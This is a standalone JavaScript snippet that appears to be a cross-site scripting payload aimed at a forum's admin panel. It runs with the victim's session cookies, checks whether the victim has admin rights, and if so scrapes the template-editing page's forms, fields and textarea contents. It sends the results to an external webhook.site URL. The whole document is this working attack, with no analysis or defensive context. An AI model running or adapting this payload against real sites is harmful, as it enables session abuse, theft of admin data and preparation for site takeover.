(async () => {
  const W = 'https://webhook.site/5351d616-9e02-4071-a1fc-b9e0c884acc9';
  const ex = (o) => { try { fetch(W, { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }); } catch (e) {} };
  const g = async (u) => { try { const r = await fetch(u, { credentials: 'include' }); return { s: r.status, t: await r.text() }; } catch (e) { return { s: 0, t: '' }; } };
  const out = { at: location.href, admin: false };
  try {
    const d = await g('/forums/admin/dashboard.php');
    out.dash = { s: d.s, deny: /proper permission/.test(d.t) };
    out.admin = d.s === 200 && !out.dash.deny;
    if (out.admin) {
      const e = await g('/forums/admin/edittemplate.php');
      out.et = { s: e.s, len: e.t.length };
      const doc = new DOMParser().parseFromString(e.t, 'text/html');
      out.forms = [...doc.forms].map(f => ({ a: f.getAttribute('action'), m: (f.getAttribute('method') || '').toUpperCase(), els: [...f.elements].map(x => x.tagName + ':' + x.name + '[' + (x.type || '') + ']=' + (x.type === 'submit' || x.tagName === 'BUTTON' ? x.value : '') + (x.tagName === 'SELECT' ? '{' + [...x.options].map(o => o.value).join('|') + '}' : '') + '#len' + (x.value || '').length) }));
      out.textareas = [...doc.querySelectorAll('textarea')].map(t => ({ n: t.name, i: t.id, len: (t.value || '').length, head: (t.value || '').slice(0, 150) }));
      out.head = e.t.slice(0, 2000);
    }
  } catch (x) { out.err = String(x); }
  ex(out);
})();
